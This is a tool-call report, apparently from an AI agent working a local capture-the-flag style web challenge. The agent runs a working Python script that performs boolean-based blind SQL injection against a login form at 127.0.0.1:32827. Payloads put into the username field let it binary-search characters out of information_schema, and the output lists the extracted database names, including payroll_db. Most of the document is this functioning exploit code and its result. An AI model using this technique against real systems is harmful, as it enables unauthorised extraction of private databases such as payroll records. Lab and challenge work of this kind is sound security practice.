# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Call ID**: 3MpyuUeD1QhIB8BMGtGrXL3xqjI
- **Identifier**: extract_schemas

## Parameters

### Parsed Parameters (YAML)

``````````yaml
accepted-exit-codes: "0"
accepted_exit_codes: ""
command: |-
    python3 - <<'EOF'
    import urllib.request, urllib.parse

    def q(payload):
        data=urllib.parse.urlencode({'username':payload,'password':'xAAAAAAAA','submit':'submit'}).encode()
        return 'password' in urllib.request.urlopen(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10).read().decode()

    # 查询其他 schema 的表（mysql.db / information_schema.schemata）
    def extract(expr, maxlen=150):
        s=''
        for pos in range(1,maxlen+1):
            if not q(f"admin' AND ASCII(SUBSTRING({expr},{pos},1))>0 AND '1'='1"):
                break
            lo,hi=32,126
            while lo<hi:
                mid=(lo+hi)//2
                if q(f"admin' AND ASCII(SUBSTRING({expr},{pos},1))>{mid} AND '1'='1"):
                    lo=mid+1
                else:
                    hi=mid
            s+=chr(lo)
        return s

    print('SCHEMAS:', extract("(SELECT GROUP_CONCAT(schema_name) FROM information_schema.schemata)"))
    EOF
runtime_id: b0d5dfdd-d355-40ed-86d6-c733257b21ba
shell: ""
timeout: 180
``````````

## Execution Result Preview

``````````
RESULT:
{
  "accepted_exit_codes": [
    0
  ],
  "duration_ms": 2073,
  "exit_code": 0,
  "exit_code_accepted": true,
  "exit_code_available": true,
  "process_completed": true,
  "process_started": true,
  "shell": "bash",
  "termination_reason": "exit",
  "timed_out": false
}

OBSERVATIONS:
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 180 seconds timeout
[info] Stdout(stream):
SCHEMAS: information_schema,performance_schema,payroll_db

[info] Process observation complete in 2073ms: exit_code=0, exit_code_available=true, accepted=true, timed_out=false


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/98_bash_extract_schemas/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/98_bash_extract_schemas/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/98_bash_extract_schemas/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/98_bash_extract_schemas/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/98_bash_extract_schemas/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/98_bash_extract_schemas/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/98_bash_extract_schemas/manifest.json)
